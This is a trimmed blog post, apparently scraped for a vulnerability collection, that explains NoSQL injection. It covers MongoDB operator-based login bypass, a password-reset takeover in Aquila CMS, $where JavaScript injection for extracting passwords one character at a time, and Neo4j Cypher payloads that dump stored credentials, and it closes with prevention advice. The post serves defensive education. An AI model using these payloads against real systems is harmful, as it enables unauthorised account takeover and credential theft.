---
title: "What is NoSQL Injection? Exploitations and Security Best Practices"
author: Julien Bracon & Amin Traore (Vaadata)
url: https://www.vaadata.com/en/blog/what-is-nosql-injection-exploitations-and-security-best-practices/
date_published: 2025-03-25
date_scraped: 2026-11-28
platform: personal-blog
disclosed_report: none
bounty: not stated
vuln_class: nosqli
---

<!-- Raw scraped text below (trimmed). Candidate #11. Adds CVE-2024-48573 (Aquila CMS) + Cypher/Neo4j injection (distinct engine). -->

# Vaadata: NoSQL Injection

NoSQL DB types: document (MongoDB - JSON/XML docs), key-value (Redis, DynamoDB - sessions/cache), column (Cassandra, HBase), graph (Neo4j - relationships). MongoDB doc has a reserved `_id` primary key; schema-less (docs can have different fields). Tooling: `mongosh` (`use`/`show`/`find`/`insertOne`/`updateOne`/`remove`).

## Auth bypass - operator injection
PHP sink: `new MongoDB\Driver\Query(array("email"=>$_POST['email'],"password"=>$_POST['password']))`. Query `db.users.find({email:"...",password:"..."})`. User controls params -> add operators (`$eq`,`$ne`,`$gt`,`$and`). `$ne` bypass: `db.users.find({email:{$ne:"not_exist@gmail.com"},password:{$ne:"invalidPassword"}})` returns the first account. `$regex` also works. Fix: allowlist keys (email, password); parameterized queries; validate input format.

## CVE-2024-48573 (Aquila CMS) - real-world
Password-reset `resetPassword(token,password)` does `Users.findOne({resetPassToken: token})` with no check on `token`. Mongoose's `sanitizeFilter` is NOT applied to `findOne` by default. Inject `$ne` into the token param -> change the password of an account that doesn't match the token (unauth account takeover). Fix: explicitly call `sanitizeFilter`.

## Data extraction - JavaScript injection (SSJI)
`db.users.find({$where:'this.username === "<u>" && this.password === "<p>"'})`. Auth bypass with OR: `this.username === "" || true || ""=="" && ...` -> always true. Data extraction: `(this.password.match('^a.*'))` returns true only if password starts with 'a' -> char-by-char. (Less effective if the password is a hash - then crack offline with Hashcat.)

## Cypher injection (Neo4j, graph DB)
Query language = Cypher (CQL). Same principle, different payload. Film-catalogue: `MATCH (m:Movie) WHERE toLower(m.title) CONTAINS toLower('{name}') RETURN m.title AS title`. User controls `name`. Dump all films with an always-true + comment-out:
```
test') or 1=1 return m.title AS title// RETURN m.title AS title
```
Extract passwords from another node (the final `return pwd as title` keeps the response field `title` to avoid errors):
```
test') MATCH (s:Credentials) WITH s.password as pwd return pwd as title// RETURN m.title AS title
```
(`MATCH` = Cypher's `SELECT`; exit the `CONTAINS` condition, create an always-true one, chain a new query.)

## Impact note
NoSQLi data recovery is often limited to ONE collection (e.g. all blog comments, not user passwords) - unlike SQLi which can dump the whole DB. Context-dependent.

## Prevention
Prepared statements (separate data from commands); validate every param (format, no dangerous chars/operators); allowlists for authorized data fields.
